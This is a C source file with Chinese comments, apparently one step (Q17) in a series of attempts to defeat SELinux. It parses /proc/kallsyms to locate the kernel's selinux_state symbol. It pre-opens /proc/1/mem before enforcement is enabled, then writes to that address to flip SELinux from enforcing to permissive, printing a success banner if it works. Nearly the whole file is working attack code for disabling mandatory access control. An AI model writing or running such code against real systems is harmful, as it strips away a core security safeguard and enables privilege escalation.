/* Q17: 修 kallsyms 解析，取 selinux_state 真址；并诊断 /proc/1/mem 写为何 EIO。
 * 关键：/proc/kallsyms 每行 = "<addr 16hex> <type> <name>\n"。我上一版按空格偏移
 * 跳字段，把 addr 当成了 type（得到 0x7fff.../0x0 这类垃圾）。这次固定宽度取 addr。 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <unistd.h>
static int rd_enf(void){int f=open("/sys/fs/selinux/enforce",O_RDONLY);int c='?';
 if(f>=0){if(read(f,&c,1)!=1)c='?';close(f);}return c;}
int main(void){
 mkdir("/proc",0755);mkdir("/sys",0755);mkdir("/sys/fs",0755);mkdir("/sys/fs/selinux",0755);mkdir("/selinux",0755);
 mount("proc","/proc","proc",0,NULL);mount("sysfs","/sys","sysfs",0,NULL);
 mount("selinuxfs","/sys/fs/selinux","selinuxfs",0,NULL);mount("selinuxfs","/selinux","selinuxfs",0,NULL);
 printf("=== Q17 ===\n");
 int fd=open("/sepolicy",O_RDONLY);static char pol[2*1024*1024];ssize_t n=0,r;
 while((r=read(fd,pol+n,sizeof pol-n))>0)n+=r;close(fd);
 fd=open("/sys/fs/selinux/load",O_WRONLY);write(fd,pol,n);close(fd);
 printf("[p] enforce=%c\n",rd_enf());
 int mf=open("/proc/1/mem",O_RDWR);
 printf("[pre] /proc/1/mem fd=%d\n",mf);
 /* 正确解析：sscanf("%16s %c %127s") */
 FILE*f=fopen("/proc/kallsyms","r");
 char ln[512];
 unsigned long sel_base=0, getter=0, text=0, listen=0, wr=0;
 int shown=0, zero_addr=0, total=0;
 while(f&&fgets(ln,sizeof ln,f)){
   char addr[32]={0},name[256]={0};char ty='?';
   if(sscanf(ln,"%31s %c %255s",addr,&ty,name)!=3) continue;
   total++;
   unsigned long a=strtoul(addr,0,16);
   if(a==0&&ty!='b') zero_addr++;
   if(!strcmp(name,"_text")) text=a;
   if(!strcmp(name,"get_selinux_enforcing_from_kernel")) getter=a;
   if(!strcmp(name,"selinux_state")) sel_base=a;
   if(!strcmp(name,"__init_begin")) wr=a;
   if(!strcmp(name,"tcp_wfree")) listen=a;
   if(shown<5 && !strncmp(name,"selinux",7)){printf("  [ks] %s %s %c\n",addr,name,ty);shown++;}
 }
 if(f)fclose(f);
 printf("[ks] 行数=%d 地址为0的行=%d (非0即未被 kptr_restrict 遮蔽)\n",total,zero_addr);
 printf("[ks] _text=0x%lx get_selinux_enforcing_from_kernel=0x%lx selinux_state=0x%lx\n",text,getter,sel_base);
 if(sel_base&&text){
   unsigned long img_off = sel_base - text;   /* = 文件内偏移（Image 起点即 _text） */
   printf("[ks] selinux_state 的 Image 文件偏移 = 0x%lx %s\n",img_off,
          (img_off>0x3203a00)?"(.bss 不落盘，符合预期)":"");
 }
 /* 诊断 EIO：尝试多种偏移与长度，并读回 */
 if(mf>=0 && sel_base){
   char b8[8]={0};
   errno=0;ssize_t rr=pread(mf,b8,8,sel_base);
   printf("[R] pread(selinux_state,8) -> %zd errno=%d(%s) data=%02x%02x%02x%02x%02x%02x%02x%02x\n",
          rr,rr<0?errno:0,rr<0?strerror(errno):"ok",
          (unsigned char)b8[0],(unsigned char)b8[1],(unsigned char)b8[2],(unsigned char)b8[3],
          (unsigned char)b8[4],(unsigned char)b8[5],(unsigned char)b8[6],(unsigned char)b8[7]);
   char one=1;
   errno=0;ssize_t ww=pwrite(mf,&one,1,sel_base);
   printf("[W] pwrite(selinux_state,1) -> %zd errno=%d(%s)\n",ww,ww<0?errno:0,ww<0?strerror(errno):"ok");
 }
 /* 切 enforcing 后再试一次（这才是关键：fd 预开是否真能绕过 MAC） */
 fd=open("/sys/fs/selinux/enforce",O_WRONLY);write(fd,"1",1);close(fd);
 printf("[p] enforce=%c\n",rd_enf());
 if(mf>=0&&sel_base){
   char zero=0; errno=0;
   ssize_t ww=pwrite(mf,&zero,1,sel_base);
   printf("[W2] 切enforcing后 pwrite=0 -> %zd errno=%d(%s)\n",ww,ww<0?errno:0,ww<0?strerror(errno):"ok");
   printf("[W2] enforce 现在 = %c\n",rd_enf());
   if(rd_enf()=='0') printf("     ★★ 成功翻转为 permissive\n");
 }
 printf("\n=== done ===\n");sync();return 0;}
